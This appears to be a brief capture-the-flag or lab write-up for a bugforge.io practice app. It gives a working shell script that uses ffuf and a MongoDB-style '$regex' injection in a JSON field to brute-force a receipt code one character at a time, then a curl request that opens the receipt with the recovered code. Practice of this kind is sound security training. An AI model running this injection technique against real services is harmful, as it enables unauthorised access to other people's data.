## create list

```
printf '%s\n' {a..z} {0..9} > chars.txt
```

## use your session and csrf

```
URL='https://lab-****-wb0juu.labs-app.bugforge.io/api/receipts/check'
COOKIE='relaybox_session=0**********f9c792bce9cbcc43898153'
CSRF='5c3edb6cf0c7**********c54c557718dc0482527a826'
BODY='{"shipmentRef":"RB-7731-KM","code":{"$regex":"^RBX-%sFUZZ"}}'

known=''
for i in $(seq 1 6); do
  ch=$(ffuf -s -u "$URL" -X POST \
        -H "Cookie: $COOKIE" \
        -H "X-CSRF-Token: $CSRF" \
        -H 'Content-Type: application/json' \
        -d "$(printf "$BODY" "$known")" \
        -w chars.txt \
        -mr '"valid":true' \
        -rate 30 2>/dev/null | tr -d '\r\n')
  [ -z "$ch" ] && { echo "No match at position $i"; break; }
  known="$known$ch"
  echo "[+] RBX-$known"
done
echo "[=] Code: RBX-$known"
```

### then open it

```
curl -sS -k 'https://lab-17****16-s8zhav.labs-app.bugforge.io/api/receipts/open' \
  -X POST \
  -H 'Cookie: relaybox_session=84eaa6b1d****4b9ecc6abf154891a12bdc738' \
  -H 'Content-Type: application/json' \
  -H 'X-CSRF-Token: 6ba24ed7d5dcefa****11665774640cc4b4ac5b1a8c' \
  --data-raw '{"shipmentRef":"RB-7731-KM","code":"RBX-c4243e"}'
```
